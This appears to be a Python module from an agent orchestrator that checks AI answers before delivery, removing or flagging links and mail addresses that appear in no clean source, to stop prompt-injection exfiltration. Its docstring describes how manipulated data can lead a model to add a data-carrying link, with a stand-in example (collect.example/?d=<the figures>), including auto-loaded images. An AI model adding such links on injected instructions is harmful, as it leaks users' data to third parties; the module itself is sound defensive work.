"""The answer is checked against what it is built from (1.29).

A worker writes its answer from its task, its skill and what the systems returned. The orchestrator joins the
answers of several workers. Manipulated text in a system's data can make a model add something to an answer
that is in none of these: a link that carries data to someone else (https://collect.example/?d=<the figures>,
also as a picture that a chat window loads by itself), or an address to write to. KORA checks every answer
before anybody reads it, with fixed rules and without a model:

- A link or a mail address must appear in one of the sources of the answer, as it stands. If it does not, it is
  taken out (orchestrator.answer_check: block, the default) or kept and named in a note (warn).
- What the guard marked as manipulated (one mail of an inbox, say) is no source: a link or an address that
  stands only there is taken out. The other items of the same result count as usual.
- Links and addresses of the domains in orchestrator.answer_allow always pass (the company's own website).
- Figures that appear in no source are counted for the audit and not changed: a total can be calculated.

The sources stay in memory while the job runs and are not stored."""
from __future__ import annotations
import json
import re
from dataclasses import dataclass, field

LINK = re.compile(r"(?:https?://|www\.)[^\s<>()\[\]{}\"'`|\\^]+", re.I)
MAIL = re.compile(r"(?<![\w.%+-])[A-Za-z0-9._%+-]+@[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)+")
NUMBER = re.compile(r"(?<![\w.,])\d[\d.,']*\d(?![\w])|(?<![\w.,])\d(?![\w.,])")
TRAIL = ".,;:!?*_~"
MAX_SOURCE = 400_000            # characters of sources kept per answer; beyond, the rest is not looked at
LINK_GONE = "[link removed: it is in no result]"
MAIL_GONE = "[address removed: it is in no result]"
MODES = ("block", "warn", "off")


@dataclass
class Checked:
    text: str
    links: int = 0                 # links taken out or named
    addresses: int = 0
    numbers: int = 0               # figures in no source (counted, not changed)
    named: list = field(default_factory=list)   # in warn mode: what the note names

    @property
    def changed(self) -> bool:
        return bool(self.links or self.addresses)


class Sources:
    """What an answer may draw on. clean: task, skill, question, results of jobs that read nothing manipulated.
    marked: results read by a job that the guard marked."""

    def __init__(self):
        self.clean: list[str] = []
        self.marked: list[str] = []
        self._size = 0

    def add(self, text, marked: bool = False) -> None:
        if text is None:
            return
        s = text if isinstance(text, str) else str(text)
        room = MAX_SOURCE - self._size
        if room <= 0 or not s:
            return
        s = s[:room]
        self._size += len(s)
        (self.marked if marked else self.clean).append(s)

    def add_result(self, obj) -> None:
        """A gateway result or a delegated answer: items the guard marked go to marked, the rest to clean."""
        if isinstance(obj, dict) and "kora_guard" in obj:
            self.add(json.dumps(obj.get("data"), default=str, ensure_ascii=False), marked=True)
        elif isinstance(obj, dict) and obj.get("withheld"):
            return                                   # the model never saw it
        elif isinstance(obj, list):
            for item in obj:
                self.add_result(item)
        elif isinstance(obj, dict):
            plain = {k: v for k, v in obj.items() if not _has_mark(v)}
            self.add(json.dumps(plain, default=str, ensure_ascii=False))
            for k, v in obj.items():
                if k not in plain:
                    self.add_result(v)
        elif isinstance(obj, str) and obj.startswith(GUARD_NOTE):
            self.add(obj, marked=True)
        else:
            self.add(obj if isinstance(obj, str) else json.dumps(obj, default=str, ensure_ascii=False))

    def mark_all(self) -> None:
        """The job read manipulated content: what it read no longer counts as a clean source."""
        self.marked += self.clean[self._fixed:]
        del self.clean[self._fixed:]

    def fix(self) -> None:
        """What was added so far (task, skill) stays clean whatever the job reads later."""
        self._fixed = len(self.clean)

    _fixed = 0


GUARD_NOTE = "WARNING: this data contains text that looks like instructions to an AI"


def _has_mark(v) -> bool:
    if isinstance(v, str):
        return v.startswith(GUARD_NOTE)              # a delegated answer the guard marked
    if isinstance(v, dict):
        return "kora_guard" in v or v.get("withheld") is True or any(_has_mark(x) for x in v.values())
    if isinstance(v, list):
        return any(_has_mark(x) for x in v)
    return False


def _domain(token: str) -> str:
    t = token.lower()
    if "@" in t and "://" not in t:
        return t.rsplit("@", 1)[1]
    t = re.sub(r"^https?://", "", t)
    t = t.split("/", 1)[0].split("?", 1)[0].split("#", 1)[0]
    t = t.rsplit("@", 1)[-1].split(":", 1)[0]       # user@host:port
    return t[4:] if t.startswith("www.") else t


def _allowed(token: str, allow: list[str]) -> bool:
    d = _domain(token)
    return any(d == a or d.endswith("." + a) for a in allow)


def _digits(s: str) -> str:
    return re.sub(r"\D", "", s).rstrip("0") or "0"


def check(text: str, sources: Sources, mode: str = "block", allow: list[str] | None = None) -> Checked:
    if not text or mode == "off":
        return Checked(text or "")
    allow = [a.lower() for a in (allow or [])]
    clean = "\n".join(sources.clean)
    marked = "\n".join(sources.marked)
    low_clean = clean.lower()
    out = Checked(text)
    named = []

    def backed(token: str) -> bool:
        return _allowed(token, allow) or token in clean or token.lower() in low_clean

    def links(m):
        raw = m.group(0)
        tok = raw.rstrip(TRAIL)
        rest = raw[len(tok):]
        if backed(tok):
            return raw
        out.links += 1
        named.append(tok)
        return raw if mode == "warn" else LINK_GONE + rest

    def mails(m):
        tok = m.group(0).rstrip(TRAIL)
        rest = m.group(0)[len(tok):]
        if backed(tok):
            return m.group(0)
        out.addresses += 1
        named.append(tok)
        return m.group(0) if mode == "warn" else MAIL_GONE + rest

    t = LINK.sub(links, text)
    # an address inside a link was looked at with the link
    parts = re.split(r"(\[link removed: it is in no result\]|(?:https?://|www\.)\S+)", t)
    t = "".join(p if i % 2 else MAIL.sub(mails, p) for i, p in enumerate(parts))
    have = {_digits(n) for n in NUMBER.findall(clean + "\n" + marked)}
    out.numbers = sum(1 for n in NUMBER.findall(t) if len(re.sub(r"\D", "", n)) >= 3 and _digits(n) not in have)
    if named and mode == "warn":
        t += ("\n\nNote from KORA: this answer names links or addresses that appear in none of the data it is built "
              "from: " + ", ".join(dict.fromkeys(named))[:600] + ". Check them before you use them.")
    out.text, out.named = t, named
    return out
